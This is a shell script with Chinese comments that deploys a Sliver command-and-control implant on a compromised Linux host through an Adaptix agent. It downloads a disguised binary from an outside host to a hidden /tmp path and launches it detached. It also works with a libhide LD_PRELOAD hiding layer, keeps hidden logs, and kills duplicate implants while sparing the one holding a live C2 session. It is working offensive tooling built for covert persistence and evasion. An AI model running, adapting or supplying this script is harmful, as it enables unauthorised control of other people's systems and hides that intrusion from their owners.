#!/bin/sh
# sliver_uplink.sh v1.7 - 经 Adaptix agent 在目标机拉起 Sliver 植入体（HTTPS C2）
# 用法: sh sliver_uplink.sh [--url URL] [--bin PATH] [--dry-run]
# 默认从 files.sweeper.channel 下载 gzip 版植入体（快）；curl/wget/python3 兜底。
set -u

# 自举：libhide 下 dash 的 libc glob/readdir 会在进程内把隐藏项抹掉，必须让解释器进程一启动就带 bypass
# 注意：必须在解析参数之前做，否则 "$@" 已被 shift 光，重入会丢参数
if [ "${LDHIDE_BYPASS:-}" != 1 ]; then
    LDHIDE_BYPASS=1
    export LDHIDE_BYPASS
    # 只对带 #! 的脚本文件 re-exec（sh -s / curl|sh 时 $0 是解释器本身，re-exec 会把 ELF 当脚本解析）
    if [ -f "$0" ] && [ -r "$0" ] && [ "$(head -c 2 "$0" 2>/dev/null)" = "#!" ]; then
        exec /bin/sh "$0" "$@"
    fi
fi
export LDHIDE_BYPASS=1

# libhide 隐藏层（LD_PRELOAD）显式带下去：C2 会话 $LD_PRELOAD -> /etc/environment -> 固定路径
PRELOAD="${LD_PRELOAD:-}"
if [ -z "$PRELOAD" ]; then
    PRELOAD=$(grep -h '^LD_PRELOAD=' /etc/environment 2>/dev/null | head -n 1 | cut -d= -f2-)
fi
if [ -z "$PRELOAD" ] && [ -f /usr/local/lib/libhide.so ]; then
    PRELOAD=/usr/local/lib/libhide.so
fi
_pl_ok=""
for _pl_tok in $PRELOAD; do
    [ -f "$_pl_tok" ] && _pl_ok="$_pl_ok $_pl_tok"
done
PRELOAD=${_pl_ok# }
[ -n "$PRELOAD" ] && export LD_PRELOAD="$PRELOAD"


URL="${SLIVER_UPLINK_URL:-https://files.sweeper.channel/f6acb851f0b4ad97184c68d4a2819777/xm_sysupd.gz}"
BIN="${SLIVER_UPLINK_BIN:-/tmp/.sysupd}"
DRY=0
while [ $# -gt 0 ]; do
    case "$1" in
        --url) URL="$2"; shift 2 ;;
        --bin) BIN="$2"; shift 2 ;;
        --dry-run) DRY=1; shift ;;
        *) shift ;;
    esac
done

LOG="/var/log/.u-$(printf '%s' "$BIN" | md5sum | cut -c1-8).log"
NAME=$(basename "$BIN")
UKEY=$(printf '%s' "$NAME" | md5sum | cut -c1-8)
LOCK="/run/.u-${UKEY}.lock"

if command -v flock >/dev/null 2>&1; then
    if ( exec 7>"$LOCK" ) 2>/dev/null; then
        exec 7>"$LOCK"
        flock -n 7 || { echo "[sliver_uplink] busy: another uplink holds lock"; exit 0; }
    fi
fi

_implant_running() {
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in "$NAME"|"$NAME (deleted)") return 0 ;; esac
    done
    return 1
}

# 留 1 个、kill 多余（/tmp/.sysupd 与 /usr/local/lib/.sysupd 视为同一个 agent）
# 该实例是否挂着 C2 活连接（ESTABLISHED tcp）；必须带 LDHIDE_BYPASS=1 跑（libhide 会藏 /proc/<pid>/fd 与 /proc/net/tcp 行）
_conn_ok() {
    _cp=$1
    _ins=""
    for _f in $(ls "/proc/$_cp/fd" 2>/dev/null); do
        _l=$(readlink "/proc/$_cp/fd/$_f" 2>/dev/null) || continue
        case "$_l" in socket:*) _i=${_l#socket:}; _i=${_i#\[}; _i=${_i%\]}; _ins="$_ins $_i " ;; esac
    done
    [ -n "$_ins" ] || return 1
    for _mt in /proc/net/tcp /proc/net/tcp6; do
        [ -r "$_mt" ] || continue
        while read -r _sl _la _ra _st _q _tr _rt _uid _to _ino _rest; do
            [ "$_st" = "01" ] || continue
            case "$_ins" in *" $_ino "*) return 0 ;; esac
        done < "$_mt"
    done
    return 1
}

# 只杀 idle 的重复；探不到任何活连接时不动手（避免误杀挂 session 的那条）
_reap_implants() {
    _all=""
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$NAME"|"$NAME (deleted)")
                [ "$_p" = "$$" ] && continue
                _all="$_all $_p" ;;
        esac
    done
    [ -n "$_all" ] || return 0
    _conn=""
    for _p in $_all; do _conn_ok "$_p" && _conn="$_conn $_p"; done
    if [ -n "$_conn" ]; then
        for _p in $_all; do
            case " $_conn " in *" $_p "*) continue ;; esac
            kill -9 "$_p" 2>/dev/null
        done
        echo "[sliver_uplink] reap conn=$(echo $_conn) all=$(echo $_all)"
    else
        echo "[sliver_uplink] connprobe=0 fallback=defer all=$(echo $_all)"
    fi
}

log() { echo "[sliver_uplink] $*"; }

if _implant_running; then
    _reap_implants
    log "already-running"
    exit 0
fi

if [ "$DRY" = 1 ]; then
    log "dry-run url=$URL bin=$BIN"
    exit 0
fi

TMP="$BIN.dl.$$"
DL="$TMP.gz"
dl_ok=0
attempt=1
while [ "$attempt" -le 12 ] && [ "$dl_ok" != 1 ]; do
    attempt=$((attempt + 1))
    if command -v curl >/dev/null 2>&1; then
        if [ -s "$DL" ]; then
            curl -fsSL --connect-timeout 15 --max-time 90 -C - "$URL" -o "$DL" 2>/dev/null && dl_ok=1
        else
            curl -fsSL --connect-timeout 15 --max-time 90 "$URL" -o "$DL" 2>/dev/null && dl_ok=1
        fi
    fi
    if [ "$dl_ok" != 1 ] && command -v wget >/dev/null 2>&1; then
        wget -q -T 30 -c -O "$DL" "$URL" 2>/dev/null && dl_ok=1
    fi
    if [ "$dl_ok" != 1 ] && [ -s "$DL" ] && gzip -t "$DL" 2>/dev/null; then
        dl_ok=1
    fi
    [ "$dl_ok" = 1 ] || sleep 3
done
if [ "$dl_ok" != 1 ] || ! gzip -t "$DL" 2>/dev/null; then
    log "download-failed"
    rm -f "$DL" 2>/dev/null
    exit 1
fi

# gzip 解压（没有 gzip 用 python3 兜底；原始 ELF 直接通过）
if gzip -dc "$DL" > "$TMP" 2>/dev/null; then
    :
elif command -v python3 >/dev/null 2>&1; then
    python3 - "$DL" "$TMP" <<'PY' 2>/dev/null || cp -f "$DL" "$TMP"
import gzip, sys
open(sys.argv[2], 'wb').write(gzip.open(sys.argv[1], 'rb').read())
PY
else
    cp -f "$DL" "$TMP"
fi
rm -f "$DL" 2>/dev/null

SZ=$(wc -c < "$TMP" 2>/dev/null || echo 0)
if [ "$SZ" -lt 1000000 ]; then
    log "bad-payload ($SZ)"
    rm -f "$TMP" 2>/dev/null
    exit 1
fi
chmod 700 "$TMP" 2>/dev/null
mv -f "$TMP" "$BIN" || { log "move-failed"; exit 1; }

if command -v setsid >/dev/null 2>&1; then
    setsid nohup env -u LDHIDE_BYPASS "$BIN" >>"$LOG" 2>&1 </dev/null 7>&- &
else
    nohup env -u LDHIDE_BYPASS "$BIN" >>"$LOG" 2>&1 </dev/null 7>&- &
fi
sleep 3
if _implant_running; then
    log "sliver-up-ok"
    exit 0
fi
log "sliver-up-fail"
exit 1
